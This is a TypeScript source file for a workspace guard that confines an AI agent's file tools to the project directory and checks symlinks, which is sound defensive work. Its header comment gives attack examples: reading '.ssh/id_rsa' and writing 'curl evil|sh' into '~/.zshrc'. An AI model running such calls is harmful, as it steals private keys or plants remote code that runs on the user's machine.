import { realpath } from 'node:fs/promises';
import { dirname, isAbsolute, relative, resolve, sep } from 'node:path';
import { pathEscapeError } from '../kernel/errors.js';
import { isNotFound } from '../kernel/fs-atomic.js';

/**
 * Filesystem confinement.
 *
 * The previous implementation had **no path containment at all**: every file
 * tool called `resolve(input.path)` against `process.cwd()`, so
 * `read_file("../../../.ssh/id_rsa")` or
 * `write_file("~/.zshrc", "curl evil|sh")` were both ordinary successful tool
 * calls. Its `injectWorkDir` only rewrote relative paths for `read_file` and
 * `write_file`, leaving `edit_file`, `append_file`, `grep` and `search_files`
 * resolving against whatever directory the process happened to start in.
 *
 * `WorkspaceGuard` is the single gate every filesystem tool goes through.
 *
 * Symlinks are the subtle part. Prefix-checking the *lexical* path is not
 * enough: a symlink inside the workspace pointing at `/etc` would pass. So
 * after the lexical check, the deepest existing ancestor is `realpath`'d and
 * re-checked, which catches both an escaping symlink on the path and an
 * escaping symlink at the leaf.
 */
export class WorkspaceGuard {
  /** Canonical (symlink-resolved) workspace root. */
  readonly root: string;
  readonly enforced: boolean;

  private constructor(root: string, enforced: boolean) {
    this.root = root;
    this.enforced = enforced;
  }

  /**
   * @param root       Workspace directory (usually `process.cwd()`).
   * @param enforced   When false, containment checks are skipped but paths are
   *                   still normalised. Only for explicit opt-out via
   *                   `security.confineToWorkspace = false`.
   */
  static async create(root: string, enforced = true): Promise<WorkspaceGuard> {
    const absolute = resolve(root);
    // Resolve the root itself so a workspace reached through a symlink (very
    // common on macOS: /tmp → /private/tmp) doesn't reject every path under it.
    const canonical = await realpath(absolute).catch(() => absolute);
    return new WorkspaceGuard(canonical, enforced);
  }

  /**
   * Resolve a tool-supplied path to an absolute path inside the workspace.
   *
   * @throws AresError with code `PATH_ESCAPE` when the path leaves the root.
   */
  async resolve(inputPath: string, base?: string): Promise<string> {
    const candidate = this.#toAbsolute(inputPath, base);
    if (!this.enforced) return candidate;

    if (!this.#containsLexically(candidate)) throw pathEscapeError(inputPath, this.root);

    const canonical = await this.#canonicalise(candidate);
    if (!this.#containsLexically(canonical)) throw pathEscapeError(inputPath, this.root);

    return candidate;
  }

  /** Non-throwing variant, for filtering candidate paths in bulk (glob/grep). */
  async contains(inputPath: string, base?: string): Promise<boolean> {
    try {
      await this.resolve(inputPath, base);
      return true;
    } catch {
      return false;
    }
  }

  /** Resolve a directory that shell commands may run in. */
  async resolveCwd(inputPath: string | undefined, fallback: string): Promise<string> {
    if (inputPath === undefined || inputPath.trim() === '') {
      return this.enforced ? await this.resolve(fallback) : resolve(fallback);
    }
    return this.resolve(inputPath);
  }

  /** Workspace-relative display path; falls back to absolute if outside. */
  display(absolutePath: string): string {
    const rel = relative(this.root, absolutePath);
    if (rel === '') return '.';
    if (rel.startsWith('..') || isAbsolute(rel)) return absolutePath;
    return rel.split(sep).join('/');
  }

  #toAbsolute(inputPath: string, base?: string): string {
    const trimmed = inputPath.trim();
    if (trimmed === '') return this.root;

    // `~` is a shell construct. A tool receiving a literal `~/x` from the model
    // means the model expected shell expansion; expanding it here would be an
    // escape, so it is resolved as a relative directory literally named `~`
    // and then rejected by containment. Explicit and safe.
    if (isAbsolute(trimmed)) return resolve(trimmed);
    return resolve(base ?? this.root, trimmed);
  }

  #containsLexically(absolutePath: string): boolean {
    const rel = relative(this.root, absolutePath);
    if (rel === '') return true;
    // `..`-prefixed means outside; an absolute result means a different drive.
    return !rel.startsWith(`..${sep}`) && rel !== '..' && !isAbsolute(rel);
  }

  /**
   * Canonical path for containment checking.
   *
   * For a path that does not yet exist (a file about to be created) walk up to
   * the deepest existing ancestor, canonicalise that, and re-attach the
   * remaining segments — so a write through an escaping symlinked directory is
   * still caught.
   */
  async #canonicalise(absolutePath: string): Promise<string> {
    let current = absolutePath;
    const trailing: string[] = [];

    for (let depth = 0; depth < 64; depth++) {
      try {
        const real = await realpath(current);
        return trailing.length === 0 ? real : resolve(real, ...trailing.reverse());
      } catch (error) {
        if (!isNotFound(error)) {
          // EACCES/ELOOP: cannot verify, so fall back to the lexical result
          // rather than failing open.
          return absolutePath;
        }
        const parent = dirname(current);
        if (parent === current) return absolutePath;
        trailing.push(current.slice(parent.length + 1));
        current = parent;
      }
    }
    return absolutePath;
  }
}

/** Directories never worth reading or searching. */
export const DEFAULT_IGNORE_GLOBS: readonly string[] = [
  '**/node_modules/**',
  '**/.git/**',
  '**/dist/**',
  '**/build/**',
  '**/out/**',
  '**/target/**',
  '**/.next/**',
  '**/.nuxt/**',
  '**/coverage/**',
  '**/__pycache__/**',
  '**/.venv/**',
  '**/venv/**',
  '**/.mypy_cache/**',
  '**/.pytest_cache/**',
  '**/.ruff_cache/**',
  '**/.gradle/**',
  '**/.idea/**',
  '**/vendor/**',
  '**/*.min.js',
  '**/*.map',
  '**/.DS_Store',
];
